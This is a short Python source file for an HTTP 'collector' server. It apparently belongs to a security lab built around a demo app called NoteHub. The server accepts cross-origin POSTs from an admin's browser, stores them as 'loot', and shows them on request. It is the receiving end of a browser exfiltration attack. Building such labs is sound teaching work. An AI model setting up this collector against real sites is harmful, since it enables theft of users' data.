"""
The attacker's collector. Catches whatever the admin's browser exfiltrates.
Runs on :8000. View loot at http://localhost:8000/ or in the container logs.
"""
import datetime
import json
import os
from http.server import BaseHTTPRequestHandler, HTTPServer

HOST = os.environ.get("HOST", "127.0.0.1")
LOOT = []


class Handler(BaseHTTPRequestHandler):
    def _cors(self):
        self.send_header("Access-Control-Allow-Origin", "*")

    def do_OPTIONS(self):
        self.send_response(204)
        self._cors()
        self.send_header("Access-Control-Allow-Headers", "*")
        self.send_header("Access-Control-Allow-Methods", "POST, GET, OPTIONS")
        self.end_headers()

    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        data = self.rfile.read(length).decode("utf-8", "replace")
        LOOT.append(data)
        ts = datetime.datetime.now().isoformat(timespec="seconds")
        print(f"\n[+] POST {self.path}  @ {ts}", flush=True)
        try:
            print(json.dumps(json.loads(data), indent=2), flush=True)
        except Exception:
            print(data, flush=True)
        self.send_response(200)
        self._cors()
        self.end_headers()
        self.wfile.write(b"ok")

    def do_GET(self):
        self.send_response(200)
        self._cors()
        self.send_header("Content-Type", "text/plain; charset=utf-8")
        self.end_headers()
        if LOOT:
            body = "NoteHub collector - loot received:\n\n" + "\n---\n".join(LOOT) + "\n"
        else:
            body = "NoteHub collector - no loot yet.\n"
        self.wfile.write(body.encode("utf-8"))

    def log_message(self, *args):
        pass  # silence default per-request logging; we print our own


if __name__ == "__main__":
    print(f"[*] Listening on {HOST}:8000", flush=True)
    HTTPServer((HOST, 8000), Handler).serve_forever()
